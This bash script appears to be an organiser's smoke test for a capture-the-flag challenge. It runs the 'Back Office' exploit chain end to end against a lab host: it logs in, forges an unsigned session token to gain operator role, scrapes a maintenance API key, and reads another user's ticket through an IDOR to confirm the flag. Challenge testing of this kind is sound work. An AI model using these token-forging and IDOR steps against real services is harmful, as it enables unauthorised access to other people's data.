#!/usr/bin/env bash
# Run the Back Office chain end to end against <host> and compare the flag
# with FLAG_BACKOFFICE from event.env. Exit 0 only if the full chain returns it.
#   scripts/chain-smoke.sh <host>          (EVENT_ENV overrides the env file path)
# Each failed step prints "FAIL: <step>" to stderr. Never prints the flag.
set -u

HERE="$(cd "$(dirname "$0")/.." && pwd)"
ENV_FILE="${EVENT_ENV:-$HERE/event.env}"
HOST="${1:-}"
TIMEOUT=5

fail() {
  echo "FAIL: $1" >&2
  exit 1
}

if [ -z "$HOST" ]; then
  echo "usage: $0 <host>" >&2
  exit 2
fi
if [ ! -r "$ENV_FILE" ]; then
  fail "env file $ENV_FILE not readable"
fi

env_value() {
  # Last KEY=VALUE line wins, like the loaders; no sourcing, so no expansion.
  sed -n "s/^[[:space:]]*$1[[:space:]]*=[[:space:]]*//p" "$ENV_FILE" | tail -n 1 | sed 's/[[:space:]]*$//'
}

USER_NAME="$(env_value CAPTIVE_USER)"
PIN="$(env_value CAPTIVE_PIN)"
FLAG="$(env_value FLAG_BACKOFFICE)"
if [ -z "$USER_NAME" ] || [ -z "$PIN" ] || [ -z "$FLAG" ]; then
  fail "env file is missing CAPTIVE_USER, CAPTIVE_PIN or FLAG_BACKOFFICE"
fi

WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

# 1. Log in with the Captive credentials; the response sets ops_session.
if ! curl -s --max-time "$TIMEOUT" -o /dev/null -D "$WORK/login.h" \
    --data-urlencode "user=$USER_NAME" --data-urlencode "pin=$PIN" \
    "http://$HOST:8080/login"; then
  fail "login"
fi
TOKEN="$(sed -n 's/^[Ss]et-[Cc]ookie: *ops_session=\([^;]*\).*/\1/p' "$WORK/login.h" | tr -d '\r' | head -n 1)"
if [ -z "$TOKEN" ]; then
  fail "login"
fi

# 2. Forge role=operator: the token is base64url(json).crc32(json), not signed.
FORGED="$(python3 -c '
import base64, json, zlib
raw = json.dumps({"user": "guest", "role": "operator"}, separators=(",", ":")).encode()
print(base64.urlsafe_b64encode(raw).decode().rstrip("=") + "." + format(zlib.crc32(raw), "08x"))
')" || fail "forge"
if [ -z "$FORGED" ]; then
  fail "forge"
fi

# 3. The operator page names the maintenance API key.
if ! curl -s --max-time "$TIMEOUT" -o "$WORK/operator.html" -w '%{http_code}' \
    -H "Cookie: ops_session=$FORGED" "http://$HOST:8080/operator" > "$WORK/operator.code"; then
  fail "operator"
fi
if [ "$(cat "$WORK/operator.code")" != "200" ]; then
  fail "operator"
fi
KEY="$(sed -n 's/.*X-Maint-Key: \([^<]*\)<\/code>.*/\1/p' "$WORK/operator.html" | head -n 1)"
if [ -z "$KEY" ]; then
  fail "operator (no maintenance key on the page)"
fi

# 4. The key works on the maintenance API.
LIST_CODE="$(curl -s --max-time "$TIMEOUT" -o /dev/null -w '%{http_code}' \
  -H "X-Maint-Key: $KEY" "http://$HOST:8081/v1/tickets")" || fail "tickets list"
if [ "$LIST_CODE" != "200" ]; then
  fail "tickets list"
fi

# 5. IDOR: ticket 1000 belongs to hub-admin and holds the flag.
if ! curl -s --max-time "$TIMEOUT" -o "$WORK/ticket.json" \
    -H "X-Maint-Key: $KEY" "http://$HOST:8081/v1/tickets/1000"; then
  fail "ticket 1000"
fi
if ! grep -qF -- "$FLAG" "$WORK/ticket.json"; then
  fail "flag (ticket 1000 did not hold FLAG_BACKOFFICE)"
fi

echo "OK: Back Office chain returns the flag on $HOST"
